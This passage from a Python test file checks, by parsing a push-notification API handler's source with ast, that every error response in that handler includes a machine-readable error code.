        assert body["error"] == "channel not declared in app manifest: 'not-declared'"

    def test_every_refusal_in_this_handler_carries_a_code(self):
        """Per-file ratchet. ``error-code-baseline.json`` does not list this
        module, and the repo-wide gate only fails on a NET regression across
        1300+ sites -- which a new bare refusal here could hide behind an
        unrelated conversion. This one cannot be hidden behind anything."""
        tree = ast.parse(inspect.getsource(api_push_notification))
        bare: list[int] = []
        for node in ast.walk(tree):
            if not isinstance(node, ast.Call):
                continue
            status = next(
                (kw.value for kw in node.keywords if kw.arg == "status"), None
            )
            if not isinstance(status, ast.Constant) or not isinstance(status.value, int):
                continue
            if status.value < 400 or not node.args:
                continue
            body = node.args[0]
            if not isinstance(body, ast.Dict):
                continue
            keys = {k.value for k in body.keys if isinstance(k, ast.Constant)}
            if "code" not in keys:
                bare.append(node.lineno)
        assert not bare, f"refusal(s) with no machine-readable code at offsets {bare}"
